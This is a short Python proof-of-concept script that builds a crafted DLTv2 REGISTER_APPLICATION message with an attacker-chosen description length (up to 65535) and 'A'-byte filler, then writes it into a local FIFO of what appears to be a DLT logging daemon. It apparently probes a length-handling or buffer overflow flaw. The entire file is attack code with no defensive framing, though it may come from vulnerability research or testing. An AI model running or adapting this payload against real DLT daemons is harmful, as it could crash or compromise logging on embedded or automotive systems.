#!/usr/bin/env python3
"""Send one crafted DLTv2 REGISTER_APPLICATION user message to a local FIFO."""
import argparse
import os
import struct

parser = argparse.ArgumentParser()
parser.add_argument("fifo")
parser.add_argument("output")
parser.add_argument("--length", type=int, default=512)
parser.add_argument("--fill", type=lambda x: int(x, 0), default=0x44)
args = parser.parse_args()

if not 0 <= args.length <= 65535:
    parser.error("length must be in 0..65535")

# DltUserHeader: char pattern[4] + native uint32 message (REGISTER_APPLICATION=2).
# V2 body: apidlen:u8, apid, pid_t:u32, description_length:u32, description.
header = b"DUH\x01" + struct.pack("=I", 2)
apid = b"TAUF"
body = bytes([len(apid)]) + apid + struct.pack("=iI", 1337, args.length)
description = bytes([0x41]) * min(args.length, 256)
description += bytes([args.fill & 0xFF]) * max(0, args.length - 256)
payload = header + body + description

with open(args.output, "wb") as f:
    f.write(payload)
print(f"PAYLOAD bytes={len(payload)} desc_len={args.length} "
      f"desc_sha256=", end="")
import hashlib
print(hashlib.sha256(description).hexdigest())
print(f"PAYLOAD_HEAD {payload[:25].hex()}")
print(f"PAYLOAD_TAIL {payload[-32:].hex()}")

fd = os.open(args.fifo, os.O_WRONLY)
try:
    sent = os.write(fd, payload)
finally:
    os.close(fd)
print(f"WIRE_SENT {sent}")
